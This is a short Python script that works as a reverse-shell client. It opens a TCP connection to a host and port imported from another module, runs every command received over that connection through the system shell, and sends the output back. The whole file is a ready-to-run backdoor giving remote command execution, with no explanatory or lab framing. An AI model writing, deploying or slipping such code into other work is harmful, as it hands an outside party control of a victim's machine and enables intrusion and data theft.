import socket
import subprocess
from name import HOST, PORT

name = HOST, PORT

c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
c.connect((name))

while True:
    data = c.recv(1024).decode().strip()

    if not data:
        continue
    if data == "exit":
        break
    try:
        res = subprocess.run(
            data,
            shell=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            timeout=10
        )
        c.sendall(res.stdout.encode())
    except subprocess.CalledProcessError as e:
        print(f"Error {e}")
c.close()